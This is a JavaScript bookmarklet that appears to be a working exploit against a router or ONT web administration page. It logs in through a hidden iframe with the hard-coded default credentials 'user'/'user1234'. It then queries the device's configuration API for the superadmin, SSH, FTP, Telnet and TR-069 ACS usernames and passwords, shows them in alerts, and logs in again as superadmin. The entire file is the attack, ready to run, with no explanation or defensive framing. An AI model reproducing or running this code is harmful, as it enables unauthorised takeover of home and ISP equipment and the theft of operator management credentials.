javascript:(() => {
    const code = String.raw`
(async function() {
    function log(s) { console.log('[PwnC] ' + s); }
    function sleep(ms) { return new Promise(r => setTimeout(r, ms)); }

    function getFrame() {
        let iframe = document.getElementById('pwnc_superadmin_frame');
        if (!iframe) {
            iframe = document.createElement('iframe');
            iframe.id = 'pwnc_superadmin_frame';
            iframe.style.cssText = 'position:fixed;left:-10000px;top:-10000px;width:1px;height:1px;opacity:0;';
            document.documentElement.appendChild(iframe);
        }
        return iframe;
    }

    function frameWindow(iframe) {
        return iframe.contentWindow;
    }

    function frameDocument(iframe) {
        return iframe.contentDocument || iframe.contentWindow.document;
    }

    async function loadFrame(url) {
        const iframe = getFrame();
        await new Promise(resolve => {
            iframe.onload = () => resolve();
            iframe.src = url;
        });
        await sleep(300);
        return iframe;
    }

    async function waitForLoginForm(iframe) {
        for (let i = 0; i < 50; i++) {
            const doc = frameDocument(iframe);
            if (doc && doc.getElementById('user_name') && doc.getElementById('loginpp')) return true;
            await sleep(200);
        }
        return false;
    }

    async function waitForMainApp(iframe) {
        for (let i = 0; i < 80; i++) {
            const win = frameWindow(iframe);
            if (String(win.location.href).includes('main.html') && win.$post && win.x_WebUserInfo_obj) return true;
            await sleep(250);
        }
        return false;
    }

    async function loginInFrame(user, pass) {
        const iframe = await loadFrame('/login.html');
        if (!await waitForLoginForm(iframe)) throw new Error('login form did not load');
        const doc = frameDocument(iframe);
        const win = frameWindow(iframe);
        doc.getElementById('user_name').value = user;
        doc.getElementById('loginpp').value = pass;
        win.onLogin(1);
        if (!await waitForMainApp(iframe)) throw new Error('login did not reach main.html for ' + user);
        return iframe;
    }

    async function getDeviceUser(win) {
        try {
            const dev = await win.$post('get_device_info', null, 'nocheck');
            return dev && dev.user;
        } catch (e) {
            return undefined;
        }
    }

    try {
        let iframe = await loginInFrame('user', 'user1234');
        let W = frameWindow(iframe);
        const currentUser = await getDeviceUser(W);
        log('OK: frame session user level is ' + currentUser + ' (1=user)');

        log('Obteniendo superadmin...');
        const creds = await W.$post('get_value_by_xmlnode', {
            WebSuperUsername: W.x_WebUserInfo_obj + W.x_WebUserInfo_WebSuperUsername,
            WebSuperPassword: W.x_WebUserInfo_obj + 'WebSuperPassword',
            WebUsername:      W.x_WebUserInfo_obj + W.x_WebUserInfo_WebUsername,
            WebPassword:      W.x_WebUserInfo_obj + 'WebPassword',
            WebServicePort:   W.x_WebServicePort_obj,
            HttpsWebPort:     W.x_HttpsWebPort_obj
        });
        log('Superadmin: ' + creds.WebSuperUsername + ' / ' + creds.WebSuperPassword);
        log('Regular:    ' + creds.WebUsername + ' / ' + creds.WebPassword);
        log('Web ports:  ' + creds.WebServicePort + ' (HTTP), ' + creds.HttpsWebPort + ' (HTTPS)');

        log('Obteniendo SSH/FTP/Telnet service config...');
        const svc = await W.$post('get_value_by_xmlnode', {
            SshEnable:    W.x_ServiceManage_obj + 'SshEnable',
            SshPort:      W.x_ServiceManage_obj + 'SshPort',
            SshUserName:  W.x_ServiceManage_obj + 'SshUserName',
            SshPassword:  W.x_ServiceManage_obj + 'SshPassword',
            FtpEnable:    W.x_ServiceManage_obj + W.x_ServiceManage_FtpEnable,
            FtpPort:      W.x_ServiceManage_obj + 'FtpPort',
            FtpUserName:  W.x_ServiceManage_obj + W.x_ServiceManage_FtpUserName,
            FtpPassword:  W.x_ServiceManage_obj + W.x_ServiceManage_FtpPassword,
            TelnetEnable: W.x_ServiceManage_obj + 'TelnetEnable',
            TelnetPort:   W.x_ServiceManage_obj + 'TelnetPort'
        });
        log('SSH:    ' + svc.SshUserName + ' / ' + svc.SshPassword + ' (port ' + svc.SshPort + ', enabled=' + svc.SshEnable + ')');
        log('FTP:    ' + svc.FtpUserName + ' / ' + svc.FtpPassword + ' (port ' + svc.FtpPort + ', enabled=' + svc.FtpEnable + ')');
        log('Telnet: port ' + svc.TelnetPort + ', enabled=' + svc.TelnetEnable);

        log('Obteniendo credenciales TR-069 ACS...');
        const acs = await W.$post('get_value_by_xmlnode', {
            ACS_URL:      W.x_ManagementServer_obj + W.x_MgS_URL,
            ACS_Username: W.x_ManagementServer_obj + W.x_MgS_Username,
            ACS_Password: W.x_ManagementServer_obj + W.x_MgS_Password,
            CR_Username:  W.x_ManagementServer_obj + W.x_MgS_ConnectionRequestUsername,
            CR_Password:  W.x_ManagementServer_obj + W.x_MgS_ConnectionRequestPassword
        });
        log('ACS URL: ' + acs.ACS_URL);
        log('ACS:     ' + acs.ACS_Username + ' / ' + acs.ACS_Password);
        log('ConnReq: ' + acs.CR_Username + ' / ' + acs.CR_Password);

        log('Switching hidden frame to superadmin session...');
        try { await W.$post('logout', {}); } catch(e) {}
        await sleep(1000);
        iframe = await loginInFrame(creds.WebSuperUsername, creds.WebSuperPassword);
        W = frameWindow(iframe);

        const dev = await W.$post('get_device_info', null, 'nocheck');
        const menu = Array.from(frameDocument(iframe).querySelectorAll('.topmenu')).map(e => e.textContent.trim());
        const isAdmin = menu.includes('Security') && menu.includes('Application');
        alert('Admin level: ' + dev.user + ' (0=admin, 1=user)');
        log('Admin menu:  ' + menu.join(' / '));
        alert('Admin OK:    ' + isAdmin);
        log('');
        log('=== RESUMEN ===');
        alert('Superadmin: ' + creds.WebSuperUsername + ' / ' + creds.WebSuperPassword);
        alert('SSH:        ' + svc.SshUserName + ' / ' + svc.SshPassword + ' (port ' + svc.SshPort + ')');
        alert('FTP:        ' + svc.FtpUserName + ' / ' + svc.FtpPassword + ' (port ' + svc.FtpPort + ')');
        alert('ACS:        ' + acs.ACS_URL + ' | ' + acs.ACS_Username + ' / ' + acs.ACS_Password);
        alert('Operator:   ' + dev.operator_name);
        alert('Device:     ' + dev.devicetype);

        if (isAdmin) {
            window.location.href = '/main.html';
        }
    } catch (e) {
        alert('FAILED: ' + e.message);
        console.error(e);
    }
})();
    `;
    document.documentElement.appendChild(document.createElement('script')).text = code;
})();
